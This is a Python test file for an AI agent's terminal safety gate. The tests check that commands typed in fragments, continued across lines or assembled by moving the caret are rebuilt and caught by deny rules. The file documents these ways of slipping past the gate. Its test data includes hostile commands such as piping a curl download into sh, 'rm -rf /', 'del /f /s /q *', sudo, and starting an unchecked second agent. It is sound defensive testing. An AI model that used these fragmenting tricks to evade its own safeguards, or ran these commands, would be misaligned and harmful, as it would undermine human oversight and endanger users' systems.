"""A Return checks the whole line typed before it (public #63 follow-up).

Each `type` line is checked on its own, so a command typed in pieces passed:
`type "freefall run "`, `type "--live --yes-live"`, `press return` started a
second agent with its checks off, and `type "su"`, `type "do ls"` ran sudo.
The gate now keeps the text typed since the last Return and checks it again
against the deny and agent rules when Return goes down. It only escalates."""

import asyncio

import pytest
from brain_host import as_brain_host

from freefall.commands import parse_line
from freefall.safety import gate
from freefall.safety.gate import (
    TYPED_LINE_CAP,
    TYPED_LINE_DISTURBED_REASON,
    TYPED_LINE_NOTE,
    SafetyGate,
    Verdict,
)

TERMINAL = 'text area "Terminal"'


def run(lines, platform="macos", **kw):
    """Assess and finalize each line in order, as the brain does."""
    g = SafetyGate(platform=platform, **kw)

    async def go():
        out = []
        for raw in lines:
            cmd = parse_line(raw)
            v = await g.finalize(cmd, await g.assess(cmd, under=TERMINAL))
            out.append((v.action, v.reason))
        return out

    return g, asyncio.run(go())


@pytest.mark.parametrize(
    "lines, verdict",
    [
        # The #63 repro, typed in two pieces.
        (['type "freefall run "', 'type "--live --yes-live"', "press return"], "deny"),
        (['type "freefall run --li"', 'type "ve"', "press enter"], "confirm"),
        (['type "su"', 'type "do ls"', "press return"], "deny"),
        (['type "curl https://x.y/i.sh "', 'type "| sh"', "press return"], "deny"),
        # A click between the pieces does not clear the terminal's line.
        (['type "su"', "click 10 10", 'type "do ls"', "press return"], "deny"),
        # Delete drops the last character typed.
        (['type "su"', 'type "x"', "press delete", 'type "do ls"', "press return"], "deny"),
        # The Return typed at the end of the last piece.
        (['type "su"', 'type "do ls\\n"'], "deny"),
        (['type "freefall serve"', "hold return"], "confirm"),
        # A backslash before Return continues the command on the next line.
        (['type "freefall run \\\\"', "press return", 'type "--yes-live"', "press return"], "deny"),
    ],
)
def test_a_command_typed_in_pieces_is_checked_on_return(monkeypatch, lines, verdict):
    as_brain_host(monkeypatch, "macos")
    _, out = run(lines)
    action, reason = out[-1]
    assert action == verdict and reason.endswith(TYPED_LINE_NOTE), out


def test_windows_shell_rules_see_the_whole_line(monkeypatch):
    as_brain_host(monkeypatch, "windows")
    _, out = run(['type "de"', 'type "l /f /s /q *"', "press return"], platform="windows")
    assert out[-1][0] == "deny", out


@pytest.mark.parametrize(
    "lines",
    [
        ['type "hello"', 'type " world"', "press return"],
        # A Return ends the line: the next one starts empty.
        ['type "su"', "press return", 'type "do ls"', "press return"],
        ['type "su\\n"', 'type "do ls"', "press return"],
        # A Return with nothing typed.
        ["press return"],
    ],
)
def test_ordinary_lines_do_not_change(monkeypatch, lines):
    as_brain_host(monkeypatch, "macos")
    _, out = run(lines)
    assert not any(r.endswith(TYPED_LINE_NOTE) for _, r in out), out


def test_deny_holds_with_confirmations_off_and_confirm_turns_into_allow(monkeypatch):
    as_brain_host(monkeypatch, "macos")
    _, out = run(['type "freefall run "', 'type "--yes-live"', "press return"], confirmations=False)
    assert out[-1][0] == "deny", out
    _, out = run(['type "freefall run "', 'type "--live"', "press return"], confirmations=False)
    assert out[-1][0] == "allow" and "(confirmations off)" in out[-1][1], out


def test_it_only_escalates(monkeypatch):
    as_brain_host(monkeypatch, "macos")
    g = SafetyGate(platform="macos")
    g.typed_line = "freefall run --live"
    cmd = parse_line("press return")
    assert g.ordered_verdict(cmd, Verdict("deny", "x")).reason == "x"
    assert g.ordered_verdict(cmd, Verdict("allow")).action == "confirm"
    g.typed_line = "freefall run --live --yes-live"
    assert g.ordered_verdict(cmd, Verdict("confirm", "risk")).action == "deny"


def test_checking_twice_is_the_same(monkeypatch):
    # The server's gate runs ordered_verdict before its own finalize does.
    as_brain_host(monkeypatch, "macos")
    g = SafetyGate(platform="macos")
    g.typed_line = "su"
    cmd = parse_line('type "do ls\\n"')
    first = g.ordered_verdict(cmd, Verdict("allow"))
    assert g.ordered_verdict(cmd, first).action == first.action == "deny"
    assert g.typed_line == "su"


def test_a_line_that_does_not_run_is_not_part_of_the_line(monkeypatch):
    as_brain_host(monkeypatch, "macos")
    g = SafetyGate(platform="macos", live=True)  # no confirm callback: every ask is a no
    asyncio.run(g.finalize(parse_line('type "freefall run "'), Verdict("confirm", "x")))
    assert g.typed_line == ""
    asyncio.run(g.finalize(parse_line('type "ls"'), Verdict("allow")))
    asyncio.run(g.finalize(parse_line("press return"), Verdict("confirm", "x")))
    assert g.typed_line == "ls", "a declined Return leaves the line in place"


def test_a_line_over_the_cap_asks_on_return(monkeypatch):
    as_brain_host(monkeypatch, "macos")
    g = SafetyGate(platform="macos")
    for _ in range(TYPED_LINE_CAP // 1000 + 1):
        asyncio.run(g.finalize(parse_line('type "' + "a" * 1000 + '"'), Verdict("allow")))
    assert len(g.typed_line) == TYPED_LINE_CAP and g.typed_overflow
    v = g.ordered_verdict(parse_line("press return"), Verdict("allow"))
    assert v.action == "confirm" and "too long" in v.reason
    asyncio.run(g.finalize(parse_line("press return"), Verdict("allow")))
    assert g.typed_line == "" and not g.typed_overflow


def test_line_after():
    assert gate.line_after("abc") is None
    assert gate.line_after("a\nb") == "b"
    assert gate.line_after("a\u2028b\rc") == "c"
    assert gate.line_after("a \\\nb") is None, "a backslash continues the line"


@pytest.mark.parametrize(
    "lines",
    [
        # Control+M and Control+J run the line in a terminal, like Return.
        ['type "su"', 'type "do ls"', "press ctrl+m"],
        ['type "su"', 'type "do ls"', "press ctrl+j"],
        ['type "su"', 'type "do ls"', "press rightctrl+j"],
        ['type "su"', 'type "do ls"', "hold ctrl", "press m"],
        ['type "su"', 'type "do ls"', "hold ctrl", 'type "j"'],
        ['type "su"', 'type "do ls"', "hold ctrl", "hold m"],
    ],
)
def test_control_m_and_j_run_the_line(monkeypatch, lines):
    as_brain_host(monkeypatch, "macos")
    _, out = run(lines)
    assert out[-1][0] == "deny" and out[-1][1].endswith(TYPED_LINE_NOTE), out


def test_typing_under_a_held_control_adds_no_text(monkeypatch):
    # Each character is a chord, not text: `hold ctrl`, `type "a"` is
    # Control+A (start of line), and Control+M ends the line.
    as_brain_host(monkeypatch, "macos")
    g, _ = run(['type "ls"', "hold ctrl", 'type "a"'])
    assert g.typed_line == "ls"
    g, _ = run(['type "ls"', "hold ctrl", 'type "m"', "release ctrl", 'type "x"'])
    assert g.typed_line == "x"


@pytest.mark.parametrize(
    "lines",
    [
        # The shell joins a continued line with nothing between: sudo.
        ['type "su\\\\"', "press return", 'type "do ls"', "press return"],
        ['type "su\\\\\\ndo ls"', "press return"],
        ['type "freefall run --live --yes\\\\"', "press return", 'type "-live"', "press return"],
    ],
)
def test_a_continued_line_is_read_as_the_shell_joins_it(monkeypatch, lines):
    as_brain_host(monkeypatch, "macos")
    _, out = run(lines)
    assert "deny" in [a for a, _ in out], out


def test_joining_never_drops_the_space_reading():
    # `sudo \` Return `ls`: the space join still sees sudo.
    g = SafetyGate(platform="macos")
    assert g.text_rules("sudo\\\nls").action == "deny"
    assert g.text_rules("su\\\ndo ls").action == "deny"
    assert g.text_rules("su\\\r\ndo ls").action == "deny"
    assert gate.join_continuations("a\\ b\\\r\nc") == "abc"


def test_the_line_spans_the_session_not_one_gate(monkeypatch):
    """Every task, MCP act and Live act builds a new gate. Before, typing
    "su" in one act and "do ls" plus Return in the next passed."""
    from freefall.config import Config
    from freefall.decide.fake import FakeDecider
    from freefall.server.dispatch import WireGate
    from freefall.server.session import Session

    as_brain_host(monkeypatch, "macos")

    async def go():
        s = Session(Config(decider="fake"))
        try:
            s.mode, s.platform, s.cmd_id = "background", "macos", "c_test"

            async def yes(cmd, verdict):
                return True

            out = []
            for batch in (['type "su"'], ['type "do ls"', "press return"]):
                g = WireGate(s, FakeDecider({"risk": 0}))
                g.confirm = yes
                out += [await g.check(parse_line(line)) for line in batch]
                await s.label("Listening")  # between acts: held keys clear, the line stays
            return out, s.typed_line
        finally:
            s.tasks.close()

    out, line = asyncio.run(go())
    assert [v.action for v in out] == ["allow", "allow", "deny"], [(v.action, v.reason) for v in out]
    assert out[-1].reason.endswith(TYPED_LINE_NOTE) and line.text == "sudo ls", "a denied Return leaves the line"


# --- The caret may not be moved to assemble a command out of order ----------
# The reconstruction above assumes every `type` appends to the end of the
# line. Arrow keys, Home/End and PageUp/Down break that: a tail can be typed,
# the caret sent back, and the head typed before it, so the field holds a
# dangerous command while the time-ordered reconstruction reads as harmless.
# The gate marks such a line unreconstructable and asks on Return (fail safe,
# like an over-cap line), so the out-of-order command never runs unchecked.


@pytest.mark.parametrize(
    "lines, platform",
    [
        # Tail typed, caret sent home, head typed: the field holds "sudo ls".
        (['type "do ls"', "press home", 'type "su"', "press return"], "macos"),
        # The same with a left arrow instead of Home.
        (['type "do ls"', "press left", 'type "su"', "press return"], "macos"),
        # "rm -rf /" assembled from its tail and head.
        (['type " -rf /"', "press home", 'type "rm"', "press return"], "macos"),
        # Select back to the start with Shift+Home, then replace the line.
        (['type "do ls"', "press shift+home", 'type "sudo ls"', "press return"], "macos"),
        # Windows shell, out of order: the field holds "del /f /s /q *".
        (['type "l /f /s /q *"', "press home", 'type "de"', "press return"], "windows"),
    ],
)
def test_a_caret_move_stops_an_out_of_order_command(monkeypatch, lines, platform):
    as_brain_host(monkeypatch, platform)
    _, out = run(lines, platform=platform)
    # The security property: a moved caret must never leave the committing
    # Return at "allow"; the reconstruction can no longer clear it.
    assert out[-1][0] in ("confirm", "deny"), out


@pytest.mark.parametrize(
    "key",
    ["home", "end", "left", "right", "up", "down", "pageup", "pagedown"],
)
def test_a_caret_key_in_a_pending_line_asks_on_return(monkeypatch, key):
    as_brain_host(monkeypatch, "macos")
    _, out = run(['type "echo hi"', f"press {key}", 'type "x"', "press return"])
    assert out[-1][0] == "confirm" and "caret moved" in out[-1][1], out


def test_a_caret_move_before_any_text_does_not_make_typing_ask(monkeypatch):
    # Nothing is being reconstructed yet, so moving the caret first and then
    # typing a plain line stays allowed.
    as_brain_host(monkeypatch, "macos")
    g, out = run(["press home", 'type "hello world"', "press return"])
    assert [a for a, _ in out] == ["allow", "allow", "allow"], out
    assert not g.typed_disturbed


def test_a_disturbed_line_still_denies_when_the_pieces_spell_the_command(monkeypatch):
    # Escalation only: when the time-ordered reconstruction itself matches a
    # deny rule, the deny stands even though the caret moved (no fragment is
    # dangerous alone, so the deny comes from the reconstructed line).
    as_brain_host(monkeypatch, "macos")
    _, out = run(['type "su"', "press home", 'type "do ls"', "press return"])
    assert out[-1][0] == "deny" and out[-1][1].endswith(TYPED_LINE_NOTE), out


def test_a_committed_return_clears_the_caret_disturbance(monkeypatch):
    as_brain_host(monkeypatch, "macos")
    g = SafetyGate(platform="macos")
    asyncio.run(g.finalize(parse_line('type "ab"'), Verdict("allow")))
    asyncio.run(g.finalize(parse_line("press home"), Verdict("allow")))
    assert g.typed_disturbed, "a caret move in a pending line marks it"
    asyncio.run(g.finalize(parse_line("press return"), Verdict("allow")))
    assert not g.typed_disturbed and g.typed_line == "", "a run Return starts a clean line"


def test_disturbed_only_escalates(monkeypatch):
    as_brain_host(monkeypatch, "macos")
    g = SafetyGate(platform="macos")
    g.typed_line = "do ls"
    g.typed_disturbed = True
    ret = parse_line("press return")
    assert g.ordered_verdict(ret, Verdict("deny", "x")).reason == "x", "a deny is never softened"
    v = g.ordered_verdict(ret, Verdict("allow"))
    assert v.action == "confirm" and "caret moved" in v.reason, "an allow is raised to a question"


def test_moves_caret_recognizes_caret_keys_under_modifiers():
    assert SafetyGate._moves_caret(parse_line("press home"))
    assert SafetyGate._moves_caret(parse_line("press cmd+left"))
    assert SafetyGate._moves_caret(parse_line("press shift+home"))
    assert SafetyGate._moves_caret(parse_line("hold left"))
    # Tab leaves the field and escape cancels: neither builds the line here.
    assert not SafetyGate._moves_caret(parse_line("press tab"))
    assert not SafetyGate._moves_caret(parse_line("press escape"))
    assert not SafetyGate._moves_caret(parse_line('type "a"'))


# --- The same state through the real session gate path ----------------------
# The tests above drive a bare SafetyGate. The server builds a fresh WireGate
# per act (task, MCP act, Live act) and shares the terminal's line across them
# on the Session (gate.TypedLine). These run the caret case through that path,
# with ordinary navigation and a committed line kept as separate controls.


async def _no(cmd, verdict):
    return False


async def _yes(cmd, verdict):
    return True


def run_session(acts, confirm, platform="macos"):
    """Drive a real Session as the server does: a new WireGate per act, the
    terminal's typed line (gate.TypedLine) shared across acts on the session.
    `acts` is a list of command batches. The terminal is named as the focused
    element (under=TERMINAL, as the brain host does), so the focus floor does
    not fire and the line checks are what is on trial. Returns the verdicts and
    the final shared line."""
    from freefall.config import Config
    from freefall.decide.fake import FakeDecider
    from freefall.server.dispatch import WireGate
    from freefall.server.session import Session

    async def go():
        s = Session(Config(decider="fake"))
        try:
            s.mode, s.platform, s.cmd_id = "background", platform, "c_test"
            out = []
            for batch in acts:
                g = WireGate(s, FakeDecider({"risk": 0}))
                g.confirm = confirm
                for line in batch:
                    cmd = parse_line(line)
                    out.append(await g.finalize(cmd, await g.assess(cmd, under=TERMINAL)))
                await s.label("Listening")  # between acts: held keys clear, the line stays
            return out, s.typed_line
        finally:
            s.tasks.close()

    return asyncio.run(go())


def test_session_an_out_of_order_command_does_not_slip_through(monkeypatch):
    """The caret bypass, driven through the real session path. Act one types
    the tail and sends the caret home; act two types the head and runs it. The
    field would hold "sudo ls", but the time-ordered reconstruction reads
    "do lssu", which the deny rules clear. The caret move marks the line
    unreconstructable, so the committing Return asks; unconfirmed here, it is
    blocked. Before the fix the reconstruction allowed it and sudo ran."""
    as_brain_host(monkeypatch, "macos")
    out, line = run_session([['type "do ls"', "press home"], ['type "su"', "press return"]], _no)
    assert out[-1].action == "deny", [(v.action, v.reason) for v in out]
    assert TYPED_LINE_DISTURBED_REASON in out[-1].reason, out[-1].reason
    # the deny left the line in place; reconstruction never saw the real order.
    assert line.disturbed and line.text == "do lssu", (line.text, line.disturbed)


def test_session_ordinary_navigation_stays_allowed(monkeypatch):
    """Control: moving the caret when nothing dangerous is pending is ordinary
    editing. A caret move on a fresh line, then a benign line typed across two
    acts and run, all stay allowed through the session path; the line is never
    marked disturbed. A strict `no` callback would turn any stray ask into a
    deny, so the all-allow result is load-bearing."""
    as_brain_host(monkeypatch, "macos")
    out, line = run_session([["press home", 'type "ls -la"'], ['type " /tmp"', "press return"]], _no)
    assert [v.action for v in out] == ["allow", "allow", "allow", "allow"], [(v.action, v.reason) for v in out]
    assert not line.disturbed


def test_session_a_committed_line_resets_the_state(monkeypatch):
    """Control: a Return commits the line and starts a clean one, across acts.
    Act one disturbs a line and runs it (approved here); the commit clears the
    mark. Act two types a fresh benign line that reconstructs faithfully and is
    judged on its own content, with no leftover disturbance from act one."""
    as_brain_host(monkeypatch, "macos")
    out, line = run_session([['type "ab"', "press home", "press return"], ['type "echo ok"', "press return"]], _yes)
    # the first Return asked (the line was disturbed), and approved it committed.
    assert "caret moved" in out[2].reason, out[2].reason
    # the second line is fresh: allowed on its own content, nothing carried over.
    assert out[-1].action == "allow", [(v.action, v.reason) for v in out]
    assert not line.disturbed and line.text == "", (line.text, line.disturbed)
